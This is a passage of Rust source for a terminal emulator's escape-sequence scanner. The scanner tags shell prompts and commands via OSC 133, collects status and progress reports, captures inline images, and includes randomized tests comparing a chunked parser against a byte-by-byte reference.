//! Intercepts shell integration markers (OSC 133) in the PTY byte stream.
//!
//! Each prompt is "tagged" inside the terminal grid itself: on receiving `133;A` we open an
//! OSC 8 hyperlink with an internal URI (`midterm:<id>`) that closes when the command starts
//! (`133;C`). That way prompt and command cells carry the mark, which travels with the text
//! across scroll, resize (reflow), and scrollback eviction.
//!
//! Midterm's own prompt also marks its chips (directory, branch, git status) with a private
//! OSC: `OSC 7717;chip=<kind>` opens one and `OSC 7717;chip=` closes it. They are translated
//! to the same mark with the kind as suffix (`midterm:<id>:<kind>`), so the block keeps its mark.
//!
//! Also collects status reports from foreground programs for the tab indicator: Claude Code
//! status (`OSC 7501`, which it only emits if we answer its `OSC 7501;?` query) and the
//! ConEmu / Windows Terminal progress bar (`OSC 9;4`). And how to resume
//! them (`OSC 7577`, Program Resume Protocol), which is signed and verified by whoever receives it.

#![forbid(unsafe_code)]

use std::io::Write;

pub const MARK_SCHEME: &str = "midterm:";

/// Undoes every keyboard mode set through the Kitty protocol (`CSI < u` and `CSI = u`).
const KEYBOARD_RESET: &[u8] = b"\x1b[<99u\x1b[=0u";

/// Reply to `OSC 7501;?`: Claude Code expects this before DA1 to publish its status.
pub const STATUS_REPLY: &[u8] = b"\x1b]7501;?\x1b\\";

/// Task status reported via `OSC 7501` (Claude Code).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ProgramState {
    Working,
    /// Waiting on the user: permission prompt, question, login…
    Blocked,
    /// Turn completed successfully.
    Done,
    Error,
    /// Idle (or an unknown state).
    Idle,
}

/// Block ID (and chip kind, if any) from an internal `midterm:<id>[:<chip>]` mark.
pub fn parse_mark(uri: &str) -> Option<(u64, Option<&str>)> {
    let rest = uri.strip_prefix(MARK_SCHEME)?;
    match rest.split_once(':') {
        Some((id, chip)) => Some((id.parse().ok()?, Some(chip))),
        None => Some((rest.parse().ok()?, None)),
    }
}

#[derive(Debug, Clone, PartialEq)]
pub enum ScanEvent {
    #[cfg(windows)]
    Directory(std::path::PathBuf),
    PromptStart(u64),
    // `133;B`: user input starts here. `at` is the offset in `out` at that point, so the cursor
    // can be read at that exact position even if more output arrives in the same chunk.
    InputStart {
        id: u64,
        at: usize,
    },
    // `133;C`: command execution starts. `at` works like in `InputStart`: everything prior is shell output.
    CommandStart {
        id: u64,
        command: Option<String>,
        /// Exact command as executed, unmodified (see `decode_command`): safe to rerun.
        exact: bool,
        at: usize,
    },
    // Command starts with whitespace: with HIST_IGNORE_SPACE it is excluded from history (and the ↑ menu).
    Private(u64),
    CommandEnd {
        id: u64,
        exit: Option<i32>,
    },
    /// `OSC 7501;?`: must reply with `STATUS_REPLY`.
    StatusQuery,
    /// XTVERSION (`CSI > q` or `CSI > 0 q`): must reply with the terminal name and version.
    VersionQuery,
    /// `OSC 7501;state=…`: task status; empty `task` refers to the main session.
    Status {
        task: String,
        state: ProgramState,
        /// Metadata for the agents panel, if provided: identity (`app=claude-code`), activity
        /// (`msg=`, base64-encoded), and wait reason (`kind=permission`…).
        info: StatusInfo,
    },
    /// `OSC 7501;state=clear`: clears one task or, without `id`, all tasks.
    StatusClear(Option<String>),
    /// `OSC 9;4;<state>`: progress bar is active (1 normal, 3 indeterminate).
    Progress(bool),
    /// `OSC 7577;…`: how to resume the program, as is and unverified.
    Resume(Vec<u8>),
    /// Kitty graphics command (`APC G<data> ST`). `at`: offset in `out` right after it, so the
    /// image lands where the cursor was even if more output arrives in the same chunk.
    KittyGraphic {
        data: Vec<u8>,
        at: usize,
    },
    /// Sixel image (`DCS <params> q<data> ST`), same `at`.
    Sixel {
        data: Vec<u8>,
        at: usize,
    },
}

#[derive(Debug, Clone, Default, PartialEq)]
pub struct StatusInfo {
    pub app: Option<String>,
    pub msg: Option<String>,
    pub kind: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq)]
enum State {
    Ground,
    Esc,
    EscInter,
    Csi,
    Osc,
    OscEsc,
    Str,
    StrEsc,
    /// Inside an APC or DCS, which may carry an image.
    Gfx,
    /// ESC seen inside one: ends it if `\` follows, and otherwise starts another sequence.
    GfxEsc,
}

/// Maximum size for one image sequence. Kitty images arrive in 4 KB pieces; a Sixel one is whole.
const MAX_GRAPHIC: usize = 16 * 1024 * 1024;

/// Maximum buffered bytes for a generic OSC: titles and links are nowhere near this size.
const MAX_OSC: usize = 16 * 1024;
/// Maximum size for a clipboard copy (OSC 52) in base64: roughly 6 MB of text.
const MAX_COPY: usize = 8 * 1024 * 1024;

/// Maximum size for a block command (OSC 133): e.g., a pasted script at the prompt.
const MAX_COMMAND: usize = 1024 * 1024;

/// Size limit for an OSC starting with `osc`.
fn osc_limit(osc: &[u8]) -> usize {
    if osc.starts_with(b"52;") {
        MAX_COPY
    } else if osc.starts_with(b"133;") {
        MAX_COMMAND
    } else {
        MAX_OSC
    }
}

pub struct Scanner {
    state: State,
    osc: Vec<u8>,
    osc_overflow: bool,
    gfx: Vec<u8>,
    /// Introducer of the current APC (`_`) or DCS (`P`).
    gfx_kind: u8,
    /// Its header says it is an image. Until known, only the header is buffered.
    gfx_image: bool,
    /// Not an image, or too large: pass it through without buffering.
    gfx_skip: bool,
    mark_open: bool,
    /// Whether a hyperlink carrying a mark has been emitted to the terminal (see `take_marked`).
    marked: bool,
    next_id: u64,
    current: u64,
    chips: u64,
    /// First bytes of the current CSI (params and intermediates) and total length so far:
    /// enough to recognize XTVERSION even when split across chunks.
    csi: [u8; 3],
    csi_len: usize,
    /// Key used by shell integration to sign `133;C` commands (`k=…;cmdline_url=…`). When set,
    /// unsigned commands (from displayed files or remote hosts) are ignored; without a key
    /// (`new`: tests, replays) any command is accepted.
    key: Option<Vec<u8>>,
}

impl Default for Scanner {
    fn default() -> Self {
        Scanner::new()
    }
}

impl Scanner {
    pub fn new() -> Scanner {
        Scanner {
            state: State::Ground,
            osc: Vec::new(),
            osc_overflow: false,
            gfx: Vec::new(),
            gfx_kind: 0,
            gfx_image: false,
            gfx_skip: false,
            mark_open: false,
            marked: false,
            next_id: 1,
            current: 0,
            chips: 0,
            csi: [0; 3],
            csi_len: 0,
            key: None,
        }
    }

    /// Creates a scanner that only accepts commands signed with `key` (the pane's shell key).
    pub fn with_key(key: Vec<u8>) -> Scanner {
        Scanner { key: Some(key), ..Scanner::new() }
    }

    fn csi_push(&mut self, bytes: &[u8]) {
        let at = self.csi_len.min(self.csi.len());
        let n = bytes.len().min(self.csi.len() - at);
        self.csi[at..at + n].copy_from_slice(&bytes[..n]);
        self.csi_len = self.csi_len.saturating_add(bytes.len());
    }

    /// Called when a CSI finishes with `final_byte`: checks whether it was XTVERSION.
    fn csi_end(&mut self, params: &[u8], final_byte: u8, events: &mut Vec<ScanEvent>) {
        if final_byte != b'q' {
            return;
        }
        self.csi_push(params);
        let params = &self.csi[..self.csi_len.min(self.csi.len())];
        if self.csi_len <= 2 && matches!(params, b">" | b">0") {
            events.push(ScanEvent::VersionQuery);
        }
    }

    /// Sets the first block ID (earlier ones come back from a restored session with their marks).
    pub fn start_at(&mut self, id: u64) {
        self.next_id = id.max(1);
    }

    /// Returns the batch for the PTY parser. Even with colors and cursor movement, the input
    /// slice can be handed over directly when nothing needs rewriting.
    #[inline(always)]
    pub fn filtered<'a>(&mut self, input: &'a [u8], out: &'a mut Vec<u8>, events: &mut Vec<ScanEvent>) -> &'a [u8] {
        out.clear();
        let from = if self.state == State::Ground {
            let Some(esc) = memchr::memchr(0x1b, input) else { return input };
            self.state = State::Esc;
            esc + 1
        } else {
            0
        };
        let tail = self.scan(input, from, out, events);
        if out.is_empty() {
            return tail;
        }
        out.extend_from_slice(tail);
        out
    }

    /// Scans `input`, always writing all output into `out` (useful in tests).
    pub fn feed(&mut self, input: &[u8], out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) {
        let tail = self.scan(input, 0, out, events);
        out.extend_from_slice(tail);
    }

    /// Only flushes the pending slice before an OSC so event byte offsets include everything
    /// prior. Returns the trailing slice without copying it.
    fn scan<'a>(&mut self, input: &'a [u8], mut i: usize, out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) -> &'a [u8] {
        let mut start = 0;
        while i < input.len() {
            let rest = &input[i..];
            match self.state {
                // Plain text: everything except ESC passes straight through.
                State::Ground => match memchr::memchr(0x1b, rest) {
                    Some(n) => {
                        self.state = State::Esc; // hold ESC until we see what follows
                        i += n + 1;
                    },
                    None => break,
                },
                State::Esc => {
                    let b = rest[0];
                    // If ESC came from the previous chunk or terminated an OSC without ST, it is
                    // not in the pending slice and must be emitted here unless it starts an OSC.
                    if i == start && b != b']' {
                        out.push(0x1b);
                    }
                    match b {
                        b']' => {
                            if i > start {
                                out.extend_from_slice(&input[start..i - 1]);
                            }
                            start = i + 1;
                            self.state = State::Osc;
                            self.osc.clear();
                            self.osc_overflow = false;
                        },
                        b'_' | b'P' => self.gfx_start(b),
                        b'[' => {
                            self.state = State::Csi;
                            self.csi_len = 0;
                        },
                        b'X' | b'^' => self.state = State::Str,
                        0x1b => {},
                        0x20..=0x2f => self.state = State::EscInter,
                        _ => self.state = State::Ground,
                    }
                    i += 1;
                },
                // Control sequence: scan until its final byte or an interrupting ESC.
                State::Csi | State::EscInter => {
                    let first_final = if self.state == State::Csi { 0x40 } else { 0x30 };
                    match rest.iter().position(|&b| b == 0x1b || (first_final..=0x7e).contains(&b)) {
                        Some(n) if rest[n] == 0x1b => {
                            self.state = State::Esc;
                            i += n + 1;
                        },
                        Some(n) => {
                            if self.state == State::Csi {
                                self.csi_end(&rest[..n], rest[n], events);
                            }
                            self.state = State::Ground;
                            i += n + 1;
                        },
                        None => {
                            if self.state == State::Csi {
                                self.csi_push(rest);
                            }
                            break;
                        },
                    }
                },
                // OSC: buffer up to its limit and decide on termination whether it is ours.
                State::Osc => {
                    let end = memchr::memchr2(0x07, 0x1b, rest);
                    self.osc_push(&rest[..end.unwrap_or(rest.len())]);
                    let Some(n) = end else { return &[] };
                    if rest[n] == 0x07 {
                        self.finish_osc(true, out, events);
                        self.state = State::Ground;
                    } else {
                        self.state = State::OscEsc;
                    }
                    i += n + 1;
                    start = i;
                },
                State::OscEsc => {
                    self.finish_osc(false, out, events);
                    if rest[0] == b'\\' {
                        self.state = State::Ground;
                        i += 1;
                    } else {
                        // ESC other than ST: closes the OSC and begins a new sequence with this byte.
                        self.state = State::Esc;
                    }
                    start = i;
                },
                // APC, DCS: passed through unchanged, keeping a copy if they carry an image. They end
                // where the emulator's parser ends them: ESC, CAN, or SUB.
                State::Gfx => match memchr::memchr3(0x1b, 0x18, 0x1a, rest) {
                    Some(n) => {
                        self.gfx_push(&rest[..n]);
                        self.state = if rest[n] == 0x1b { State::GfxEsc } else { State::Ground };
                        i += n + 1;
                    },
                    None => {
                        self.gfx_push(rest);
                        break;
                    },
                },
                State::GfxEsc => {
                    if rest[0] == b'\\' {
                        // The ESC was held back at the end of the previous chunk.
                        if i == start {
                            out.push(0x1b);
                        }
                        i += 1;
                        self.state = State::Ground;
                        self.gfx_finish(out.len() + i - start, events);
                    } else {
                        self.state = State::Esc;
                    }
                },
                // SOS, PM: pass through unchanged until ST (or BEL).
                State::Str => match memchr::memchr2(0x07, 0x1b, rest) {
                    Some(n) => {
                        self.state = if rest[n] == 0x1b { State::StrEsc } else { State::Ground };
                        i += n + 1;
                    },
                    None => break,
                },
                State::StrEsc => {
                    self.state = if rest[0] == b'\\' { State::Ground } else { State::Str };
                    i += 1;
                },
            }
        }
        // A trailing ESC waits for the first byte of the next chunk.
        let held = matches!(self.state, State::Esc | State::GfxEsc);
        let end = input.len().saturating_sub(usize::from(held));
        &input[start..end]
    }

    fn gfx_start(&mut self, kind: u8) {
        self.state = State::Gfx;
        self.gfx.clear();
        self.gfx_kind = kind;
        self.gfx_image = false;
        self.gfx_skip = false;
    }

    fn gfx_push(&mut self, chunk: &[u8]) {
        /// Sixel parameters before the `q`: three numbers at most.
        const MAX_HEADER: usize = 32;
        if self.gfx_skip || chunk.is_empty() {
            return;
        }
        if self.gfx.len().saturating_add(chunk.len()) > MAX_GRAPHIC {
            self.gfx = Vec::new();
            self.gfx_skip = true;
            return;
        }
        self.gfx.extend_from_slice(chunk);
        if self.gfx_image {
            return;
        }
        if self.gfx_kind == b'_' {
            self.gfx_image = self.gfx[0] == b'G';
            self.gfx_skip = !self.gfx_image;
        } else {
            let end = self.gfx.iter().position(|b| !(b.is_ascii_digit() || *b == b';'));
            self.gfx_image = end.is_some_and(|p| p <= MAX_HEADER && self.gfx[p] == b'q');
            self.gfx_skip = !self.gfx_image && (end.is_some() || self.gfx.len() > MAX_HEADER);
        }
        if self.gfx_skip {
            self.gfx.clear();
        }
    }

    fn gfx_finish(&mut self, at: usize, events: &mut Vec<ScanEvent>) {
        let mut data = std::mem::take(&mut self.gfx);
        if self.gfx_skip || !self.gfx_image {
            return;
        }
        if self.gfx_kind == b'_' {
            data.remove(0);
            events.push(ScanEvent::KittyGraphic { data, at });
        } else if let Some(q) = data.iter().position(|&b| b == b'q') {
            data.drain(..=q);
            events.push(ScanEvent::Sixel { data, at });
        }
    }

    /// Appends a chunk to the in-progress OSC. The size limit depends on the OSC prefix, which
    /// may arrive in this chunk: fill up to the current limit and re-check.
    fn osc_push(&mut self, mut body: &[u8]) {
        while !body.is_empty() {
            let room = osc_limit(&self.osc) - self.osc.len();
            if room == 0 {
                self.osc_overflow = true;
                return;
            }
            let (now, rest) = body.split_at(body.len().min(room));
            self.osc.extend_from_slice(now);
            body = rest;
        }
    }

    fn finish_osc(&mut self, bel: bool, out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) {
        // Handlers mutate mark state. Lend them the buffer without cloning and reclaim it for
        // the next sequence.
        let osc = std::mem::take(&mut self.osc);
        self.emit_osc(&osc, bel, out, events);
        // Do not retain a huge allocation forever after a large clipboard copy.
        if osc.capacity() <= 4 * MAX_OSC {
            self.osc = osc;
        }
    }

    fn emit_osc(&mut self, osc: &[u8], bel: bool, out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) {
        if !self.osc_overflow {
            if let Some(rest) = osc.strip_prefix(b"133;") {
                self.handle_133(rest, out, events);
                return;
            }
            if let Some(rest) = osc.strip_prefix(b"7717;") {
                self.handle_chip(rest, out);
                return;
            }
            if let Some(rest) = osc.strip_prefix(b"7501;") {
                events.extend(parse_status(rest));
                return;
            }
            if let Some(rest) = osc.strip_prefix(b"7577;") {
                events.push(ScanEvent::Resume(rest.to_vec()));
                return;
            }
            if let Some(rest) = osc.strip_prefix(b"9;4").filter(|r| r.is_empty() || r[0] == b';') {
                let state = rest.get(1..).unwrap_or(&[]).split(|b| *b == b';').next().unwrap_or(&[]);
                events.push(ScanEvent::Progress(matches!(state, b"1" | b"3")));
                return;
            }
        }
        // Command exceeded the limit: start the block anyway, without command text.
        if self.osc_overflow && osc.starts_with(b"133;") {
            self.handle_133(&osc[4..5], out, events);
            return;
        }
        // A truncated clipboard copy is not what was requested: leave the clipboard untouched
        // rather than writing partial data.
        if self.osc_overflow && osc.starts_with(b"52;") {
            return;
        }
        // A foreign OSC 8 using our scheme would also mark cells.
        if osc.starts_with(b"8;") && osc.windows(MARK_SCHEME.len()).any(|w| w == MARK_SCHEME.as_bytes()) {
            self.marked = true;
        }
        out.extend_from_slice(b"\x1b]");
        out.extend_from_slice(osc);
        if bel {
            out.push(0x07);
        } else {
            out.extend_from_slice(b"\x1b\\");
        }
    }

    fn close_mark(&mut self, out: &mut Vec<u8>) {
        if self.mark_open {
            out.extend_from_slice(b"\x1b]8;;\x1b\\");
            self.mark_open = false;
        }
    }

    fn open_mark(&mut self, out: &mut Vec<u8>) {
        let id = self.current;
        let _ = write!(out, "\x1b]8;id=mt{id};{MARK_SCHEME}{id}\x1b\\");
        self.mark_open = true;
        self.marked = true;
    }

    /// Returns whether any hyperlink carrying a mark was emitted since the last call.
    /// Subsequent output may carry it (see `blocks::MarkWatch`).
    pub fn take_marked(&mut self) -> bool {
        std::mem::take(&mut self.marked)
    }

    /// Prompt chip. Discarded outside a marked prompt (no block to attach it to).
    fn handle_chip(&mut self, payload: &[u8], out: &mut Vec<u8>) {
        if !self.mark_open {
            return;
        }
        let mut kind = payload
            .strip_prefix(b"chip=")
            .unwrap_or(&[])
            .iter()
            .copied()
            .filter(|b| b.is_ascii_alphanumeric() || *b == b'-')
            .take(64)
            .peekable();
        if kind.peek().is_none() {
            self.open_mark(out);
        } else {
            // Distinct ID per chip so two adjacent identical chips do not merge into one.
            self.chips += 1;
            let (id, n) = (self.current, self.chips);
            let _ = write!(out, "\x1b]8;id=mt{id}c{n};{MARK_SCHEME}{id}:");
            out.extend(kind);
            out.extend_from_slice(b"\x1b\\");
            self.marked = true;
        }
    }

    fn handle_133(&mut self, payload: &[u8], out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) {
        let kind = payload.first().copied().unwrap_or(0);
        let args = payload.get(1..).unwrap_or(&[]).strip_prefix(b";").unwrap_or(&[]);
        match kind {
            b'A' => {
                self.close_mark(out);
                let id = self.next_id;
                self.next_id += 1;
                self.current = id;
                self.open_mark(out);
                #[cfg(windows)]
                if let Some((key, path)) = args
                    .strip_prefix(b"k=")
                    .and_then(|s| std::str::from_utf8(s).ok())
                    .and_then(|s| s.split_once(";cwd="))
                {
                    if self.key.as_deref() == Some(key.as_bytes())
                        && std::path::Path::new(path).is_absolute()
                        && !path.contains(char::is_control)
                    {
                        events.push(ScanEvent::Directory(path.into()));
                    }
                }
                events.push(ScanEvent::PromptStart(id));
            },
            // Only inside a marked prompt: the mark stays open for the typed command.
            b'B' if self.mark_open => events.push(ScanEvent::InputStart { id: self.current, at: out.len() }),
            b'C' => {
                self.close_mark(out);
                let mut command = None;
                let mut private = false;
                let mut exact = false;
                let mut signed = self.key.is_none();
                for part in split_once_each(args) {
                    if let Some(k) = part.strip_prefix(b"k=") {
                        let k = k.split(|&b| b == b';').next().unwrap_or_default();
                        signed |= self.key.as_deref() == Some(k);
                        continue;
                    }
                    let raw = match (part.strip_prefix(b"cmdline_url="), part.strip_prefix(b"cmd=")) {
                        (Some(url), _) => {
                            exact = true;
                            percent_decode(url)
                        },
                        // Legacy integrations (e.g. an older fish setup) replace newlines with
                        // spaces: fine for display, not for rerunning.
                        (None, Some(cmd)) => cmd.to_vec(),
                        (None, None) => continue,
                    };
                    if signed {
                        private = matches!(raw.first(), Some(b' ' | b'\t'));
                        let text = String::from_utf8_lossy(&raw);
                        exact &= matches!(text, std::borrow::Cow::Borrowed(_));
                        command = Some(trim_command(&text).to_string());
                    }
                    break;
                }
                exact &= command.is_some();
                events.push(ScanEvent::CommandStart { id: self.current, command, exact, at: out.len() });
                if private {
                    events.push(ScanEvent::Private(self.current));
                }
            },
            b'D' => {
                self.close_mark(out);
                // A program that crashed leaves its keyboard mode on, and the shell would receive
                // escape sequences instead of keys. One that wants it turns it on again later.
                out.extend_from_slice(KEYBOARD_RESET);
                let exit = std::str::from_utf8(args)
                    .ok()
                    .and_then(|s| s.split(';').next())
                    .and_then(|s| s.trim().parse().ok());
                events.push(ScanEvent::CommandEnd { id: self.current, exit });
            },
            _ => {}, // ignore the rest
        }
    }
}

/// Decodes `%XX` escapes used by shell integration for control characters and literal `%`.
fn percent_decode(v: &[u8]) -> Vec<u8> {
    let hex = |b: Option<&u8>| b.and_then(|&b| (b as char).to_digit(16)).map(|d| d as u8);
    let mut out = Vec::with_capacity(v.len());
    let mut i = 0;
    while let Some(&b) = v.get(i) {
        match (b, hex(v.get(i + 1)), hex(v.get(i + 2))) {
            (b'%', Some(hi), Some(lo)) => {
                out.push(hi << 4 | lo);
                i += 3;
            },
            _ => {
                out.push(b);
                i += 1;
            },
        }
    }
    out
}

/// Trims surrounding whitespace that does not affect execution. Trailing whitespace can matter
/// after a backslash (`cd mi\ `) or when closing a multi-line command (e.g. a heredoc).
fn trim_command(cmd: &str) -> &str {
    let trimmed = cmd.trim();
    if trimmed.ends_with('\\') || trimmed.contains('\n') {
        cmd.trim_start()
    } else {
        trimmed
    }
}

/// `?` (query) or `state=<state>[:id=<task>][:key=value…]`. Also records who is reporting,
/// what it is doing, and what it is waiting on (for the agents panel).
fn parse_status(payload: &[u8]) -> Option<ScanEvent> {
    if payload.first() == Some(&b'?') {
        return Some(ScanEvent::StatusQuery);
    }
    let (mut state, mut task, mut info) = (None, String::new(), StatusInfo::default());
    // A newline separates two commands and a tab separates two words: stripping them outright
    // would fold the second into the first's comment (`ls # todo`) or join tokens together.
    let text = |v: &[u8]| {
        let s = String::from_utf8_lossy(v);
        let s = s.trim().chars().map(|c| match c {
            '\n' => '⏎',
            '\t' => '⇥',
            _ => c,
        });
        // Strip bidi overrides too, otherwise a command could read in a different order.
        let bidi = |c: char| matches!(c, '\u{61c}' | '\u{200e}' | '\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}');
        let s: String = s.filter(|c| !c.is_control() && !bidi(*c)).take(500).collect();
        (!s.trim().is_empty()).then(|| s.trim().to_string())
    };
    for field in payload.split(|b| *b == b':') {
        if let Some(v) = field.strip_prefix(b"state=") {
            state = Some(v);
        } else if let Some(v) = field.strip_prefix(b"id=") {
            task = String::from_utf8_lossy(v).into_owned();
        } else if let Some(v) = field.strip_prefix(b"app=") {
            info.app = text(v);
        } else if let Some(v) = field.strip_prefix(b"kind=") {
            info.kind = text(v);
        } else if let Some(v) = field.strip_prefix(b"msg=") {
            info.msg = base64(v).and_then(|d| text(&d));
        }
    }
    let state = match state? {
        b"clear" => return Some(ScanEvent::StatusClear((!task.is_empty()).then_some(task))),
        b"working" => ProgramState::Working,
        b"blocked" => ProgramState::Blocked,
        b"done" => ProgramState::Done,
        b"error" => ProgramState::Error,
        _ => ProgramState::Idle,
    };
    Some(ScanEvent::Status { task, state, info })
}

/// Standard or URL-safe base64 (with or without trailing `=`). Returns `None` if invalid.
fn base64(v: &[u8]) -> Option<Vec<u8>> {
    let val = |c: u8| -> Option<u32> {
        Some(match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => return None,
        } as u32)
    };
    let v: Vec<u8> = v.iter().copied().filter(|&c| c != b'=').collect();
    let mut out = Vec::with_capacity(v.len() * 3 / 4);
    for chunk in v.chunks(4) {
        let mut n = 0u32;
        for (i, &c) in chunk.iter().enumerate() {
            n |= val(c)? << (18 - 6 * i);
        }
        let bytes = [(n >> 16) as u8, (n >> 8) as u8, n as u8];
        match chunk.len() {
            4 => out.extend_from_slice(&bytes),
            3 => out.extend_from_slice(&bytes[..2]),
            2 => out.push(bytes[0]),
            _ => return None,
        }
    }
    Some(out)
}

/// The command is always last and may contain `;`, so yield the remainder after each `;`.
fn split_once_each(args: &[u8]) -> impl Iterator<Item = &[u8]> {
    std::iter::once(args).chain(memchr::memchr_iter(b';', args).map(|i| &args[i + 1..]))
}

#[cfg(test)]
impl Scanner {
    /// Original byte-by-byte version of `feed`: reference implementation for `matches_reference`.
    fn feed_reference(&mut self, input: &[u8], out: &mut Vec<u8>, events: &mut Vec<ScanEvent>) {
        let mut i = 0;
        while i < input.len() {
            if self.state == State::Ground {
                // Fast path: bulk-copy everything up to the next ESC.
                let start = i;
                while i < input.len() && input[i] != 0x1b {
                    i += 1;
                }
                out.extend_from_slice(&input[start..i]);
                if i < input.len() {
                    self.state = State::Esc; // hold ESC until we see what follows
                    i += 1;
                }
                continue;
            }
            let b = input[i];
            match self.state {
                State::Ground => unreachable!(),
                State::Esc => match b {
                    b']' => {
                        self.state = State::Osc;
                        self.osc.clear();
                        self.osc_overflow = false;
                    },
                    b'[' => {
                        out.extend_from_slice(b"\x1b[");
                        self.state = State::Csi;
                    },
                    b'_' | b'P' => {
                        out.push(0x1b);
                        out.push(b);
                        self.gfx_start(b);
                    },
                    b'X' | b'^' => {
                        out.push(0x1b);
                        out.push(b);
                        self.state = State::Str;
                    },
                    0x1b => out.push(0x1b),
                    0x20..=0x2f => {
                        out.push(0x1b);
                        out.push(b);
                        self.state = State::EscInter;
                    },
                    _ => {
                        out.push(0x1b);
                        out.push(b);
                        self.state = State::Ground;
                    },
                },
                State::EscInter => {
                    if b == 0x1b {
                        self.state = State::Esc;
                    } else {
                        out.push(b);
                        if (0x30..=0x7e).contains(&b) {
                            self.state = State::Ground;
                        }
                    }
                },
                State::Csi => {
                    if b == 0x1b {
                        self.state = State::Esc;
                    } else {
                        out.push(b);
                        if (0x40..=0x7e).contains(&b) {
                            self.state = State::Ground;
                        }
                    }
                },
                State::Osc => match b {
                    0x07 => {
                        self.finish_osc(true, out, events);
                        self.state = State::Ground;
                    },
                    0x1b => self.state = State::OscEsc,
                    _ => {
                        if self.osc.len() < osc_limit(&self.osc) {
                            self.osc.push(b);
                        } else {
                            self.osc_overflow = true;
                        }
                    },
                },
                State::OscEsc => {
                    self.finish_osc(false, out, events);
                    if b == b'\\' {
                        self.state = State::Ground;
                    } else {
                        // ESC other than ST: closes the OSC and begins a new sequence.
                        self.state = State::Esc;
                        continue; // reprocess this byte in Esc state
                    }
                },
                State::Gfx => match b {
                    0x1b => self.state = State::GfxEsc,
                    0x18 | 0x1a => {
                        out.push(b);
                        self.state = State::Ground;
                    },
                    _ => {
                        out.push(b);
                        self.gfx_push(&[b]);
                    },
                },
                State::GfxEsc => {
                    if b == b'\\' {
                        out.extend_from_slice(b"\x1b\\");
                        self.state = State::Ground;
                        self.gfx_finish(out.len(), events);
                    } else {
                        self.state = State::Esc;
                        continue; // reprocess this byte in Esc state
                    }
                },
                State::Str => {
                    out.push(b);
                    if b == 0x1b {
                        self.state = State::StrEsc;
                    } else if b == 0x07 {
                        self.state = State::Ground;
                    }
                },
                State::StrEsc => {
                    out.push(b);
                    self.state = if b == b'\\' { State::Ground } else { State::Str };
                },
            }
            i += 1;
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Chunked `feed` produces the exact same output as the byte-by-byte reference for any
    /// mixture of sequences split at any boundary.
    #[test]
    fn matches_reference() {
        const PIECES: &[&[u8]] = &[
            b"\x1b",
            b"\x1b",
            b"\x1b",
            b"]",
            b"[",
            b"\\",
            b"\x07",
            b"P",
            b"X",
            b"^",
            b"_",
            b"(",
            b"B",
            b"m",
            b";",
            b"0",
            b"hola",
            b" ",
            b"\r\n",
            b"133;A",
            b"133;B",
            b"133;C;cmd=ls",
            b"133;C;cmdline_url=a%0Ab%",
            b"133;D;1",
            b"7717;chip=git",
            b"7717;chip=",
            b"7501;?",
            b"7501;state=working",
            b"9;4;1",
            b"8;;http://x",
            b"8;;",
            b"Gi=1;QQ",
            b"1;2q#1~",
            b"+q54",
            b"\x18",
            b"31",
            b"?25h",
            b"\xc3\xb1",
            b"\x00",
        ];
        let mut seed = 0x9e3779b97f4a7c15u64;
        let mut rnd = move |n: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            (seed % n as u64) as usize
        };
        for _ in 0..2000 {
            let mut input = Vec::new();
            for _ in 0..rnd(40) + 1 {
                input.extend_from_slice(PIECES[rnd(PIECES.len())]);
            }
            // Occasional oversized OSC to exercise size limits.
            if rnd(200) == 0 {
                input.extend_from_slice(if rnd(2) == 0 { b"\x1b]0;" } else { b"\x1b]52;c;" });
                input.extend(std::iter::repeat_n(b'x', MAX_OSC + rnd(40)));
                input.extend_from_slice(b"\x07fin");
            }
            let (mut a, mut b) = (Scanner::new(), Scanner::new());
            let (mut out_a, mut out_b, mut ev_a, mut ev_b) = (Vec::new(), Vec::new(), Vec::new(), Vec::new());
            let mut at = 0;
            while at < input.len() {
                let n = (rnd(12) + 1).min(input.len() - at);
                let chunk = &input[at..at + n];
                out_b.clear();
                let got = a.filtered(chunk, &mut out_a, &mut ev_a);
                b.feed_reference(chunk, &mut out_b, &mut ev_b);
                assert_eq!(got, &out_b, "entrada: {:?}", String::from_utf8_lossy(chunk));
                at += n;
            }
            assert_eq!(ev_a, ev_b, "entrada: {:?}", String::from_utf8_lossy(&input));
            assert_eq!((a.state, a.mark_open, a.osc_overflow), (b.state, b.mark_open, b.osc_overflow));
        }
    }

    fn run(chunks: &[&[u8]]) -> (Vec<u8>, Vec<ScanEvent>) {
        let mut s = Scanner::new();
        let mut out = Vec::new();
        let mut ev = Vec::new();
        for c in chunks {
            s.feed(c, &mut out, &mut ev);
        }
        (out, ev)
    }

    #[test]
    fn ansi_is_borrowed_and_split_escapes_keep_offsets() {
        let input = b"\x1b[32mverde\x1b[0m\x1b[>0q\x1b[3;4H\x1bPabc\x1b\\";
        let (mut out, mut events) = (Vec::new(), Vec::new());
        let got = Scanner::new().filtered(input, &mut out, &mut events);
        assert!(std::ptr::eq(got, input.as_slice()));
        assert_eq!(events, [ScanEvent::VersionQuery]);

        let stream = b"\x1b]133;A\x07\x1b[32m$ \x1b]133;B\x1b\\ls\x1b]133;C;cmd=ls;pwd\x07\x1b]9;4;1\x1b[0mfin";
        for at in 0..=stream.len() {
            let (mut s, mut reference) = (Scanner::new(), Scanner::new());
            for chunk in [&stream[..at], &[], &stream[at..]] {
                let (mut bytes, mut expected) = (Vec::new(), Vec::new());
                reference.feed_reference(chunk, &mut bytes, &mut expected);
                events.clear();
                assert_eq!(s.filtered(chunk, &mut out, &mut events), bytes, "corte {at}");
                assert_eq!(events, expected, "corte {at}");
            }
        }
    }

    #[test]
    fn passthrough() {
        let input = b"hola \x1b[31mrojo\x1b[0m \x1b]0;titulo\x07 \x1b(B fin \x1bPq#0\x1b\\";
        let (out, ev) = run(&[input]);
        assert_eq!(out, input.to_vec());
        assert_eq!(ev, [ScanEvent::Sixel { data: b"#0".to_vec(), at: input.len() }]);
    }

    #[test]
    fn images_are_copied_with_the_offset_where_they_end() {
